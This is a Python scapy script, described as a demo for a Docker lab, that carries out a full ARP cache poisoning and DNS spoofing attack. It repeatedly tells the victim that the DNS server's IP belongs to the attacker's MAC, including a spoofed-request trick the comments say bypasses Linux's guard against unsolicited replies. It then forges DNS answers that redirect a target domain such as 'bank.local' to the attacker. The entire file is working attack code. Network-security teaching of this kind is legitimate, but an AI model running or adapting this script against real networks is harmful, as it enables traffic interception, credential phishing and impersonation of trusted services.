#!/usr/bin/env python3
"""
ARP + DNS spoofing demo.

Continuously poisons the victim's ARP cache so the DNS server's IP maps to
the attacker's MAC. DNS queries from the victim therefore arrive at this
container instead of the real resolver; we sniff them, forge replies that
point the target domain at our own IP, and send them back.

Designed for a 3-container Docker bridge LAN (victim / dns / attacker).
"""

import os
import sys
import threading
import time

from scapy.all import (
    ARP,
    DNS,
    DNSQR,
    DNSRR,
    IP,
    UDP,
    Ether,
    conf,
    get_if_hwaddr,
    sendp,
    sniff,
    srp,
)

VICTIM_IP = os.environ.get("VICTIM_IP", "172.28.0.10")
DNS_IP = os.environ.get("DNS_IP", "172.28.0.20")
ATTACKER_IP = os.environ.get("ATTACKER_IP", "172.28.0.30")
TARGET_DOMAIN = os.environ.get("TARGET_DOMAIN", "bank.local")
POISON_INTERVAL = float(os.environ.get("POISON_INTERVAL", "1.5"))

IFACE = conf.iface


def log(msg: str) -> None:
    print(f"[attacker] {msg}", flush=True)


def resolve_mac(ip: str, retries: int = 20) -> str:
    """ARP-request until we learn the MAC for `ip`."""
    for attempt in range(1, retries + 1):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=1,
            verbose=False,
            iface=IFACE,
        )
        for _, rcv in ans:
            return rcv.hwsrc
        log(f"  ...still waiting for ARP reply from {ip} (try {attempt}/{retries})")
        time.sleep(1)
    raise RuntimeError(f"Could not resolve MAC for {ip}")


def poison_loop(victim_mac: str, attacker_mac: str) -> None:
    """Tell the victim: '{DNS_IP} is at {attacker_mac}' on repeat.

    We send TWO frames each cycle:
      1. ARP REPLY (op=2) — the classic poison.
      2. ARP REQUEST (op=1) sourced from DNS_IP — Linux learns sender
         mappings from incoming requests too, and this bypasses the
         locktime/REACHABLE protection that drops unsolicited replies.
    """
    fake_reply = Ether(src=attacker_mac, dst=victim_mac) / ARP(
        op=2,
        hwsrc=attacker_mac,
        psrc=DNS_IP,
        hwdst=victim_mac,
        pdst=VICTIM_IP,
    )
    fake_request = Ether(src=attacker_mac, dst=victim_mac) / ARP(
        op=1,
        hwsrc=attacker_mac,
        psrc=DNS_IP,
        hwdst=victim_mac,
        pdst=VICTIM_IP,
    )
    sent = 0
    while True:
        sendp([fake_reply, fake_request], iface=IFACE, verbose=False)
        sent += 1
        if sent % 10 == 1:
            log(f"poison heartbeat #{sent}: told {VICTIM_IP} that {DNS_IP} is at {attacker_mac}")
        time.sleep(POISON_INTERVAL)


def make_response(query, attacker_mac: str, victim_mac: str):
    """Build a forged DNS A-record response pointing TARGET_DOMAIN at us."""
    qname = query[DNSQR].qname
    return (
        Ether(src=attacker_mac, dst=victim_mac)
        / IP(src=DNS_IP, dst=VICTIM_IP)
        / UDP(sport=53, dport=query[UDP].sport)
        / DNS(
            id=query[DNS].id,
            qr=1,
            aa=1,
            qd=query[DNS].qd,
            an=DNSRR(rrname=qname, ttl=60, rdata=ATTACKER_IP),
        )
    )


def make_dns_handler(attacker_mac: str, victim_mac: str):
    def handle(pkt):
        if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR) and pkt.haslayer(IP)):
            return
        if pkt[IP].src != VICTIM_IP:
            return
        if pkt[DNS].qr != 0:  # only intercept questions, not answers
            return
        qname = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
        if not qname.endswith(TARGET_DOMAIN):
            return
        spoofed = make_response(pkt, attacker_mac, victim_mac)
        sendp(spoofed, iface=IFACE, verbose=False)
        log(f"FORGED reply: {qname} -> {ATTACKER_IP}  (txid={pkt[DNS].id})")

    return handle


def main() -> int:
    attacker_mac = get_if_hwaddr(IFACE)
    log(f"interface={IFACE}  attacker_mac={attacker_mac}")
    log(f"victim={VICTIM_IP}  dns={DNS_IP}  target={TARGET_DOMAIN}")

    log(f"resolving victim MAC ({VICTIM_IP}) ...")
    victim_mac = resolve_mac(VICTIM_IP)
    log(f"  victim_mac={victim_mac}")

    log(f"resolving real DNS MAC ({DNS_IP}) ...")
    dns_mac = resolve_mac(DNS_IP)
    log(f"  dns_mac={dns_mac}  (for reference — we will impersonate this on the victim)")

    threading.Thread(
        target=poison_loop, args=(victim_mac, attacker_mac), daemon=True
    ).start()
    log("ARP poisoner running.")

    handler = make_dns_handler(attacker_mac, victim_mac)
    log("Sniffing for DNS queries from the victim ... (Ctrl-C to stop)")
    # No BPF filter: Alpine's libpcap symlinks aren't exposed to scapy's
    # ctypes loader, and we'd just see "Cannot set filter" noise. Python-side
    # filtering inside the handler is plenty fast for a demo.
    try:
        sniff(iface=IFACE, prn=handler, store=False)
    except KeyboardInterrupt:
        log("stopped.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
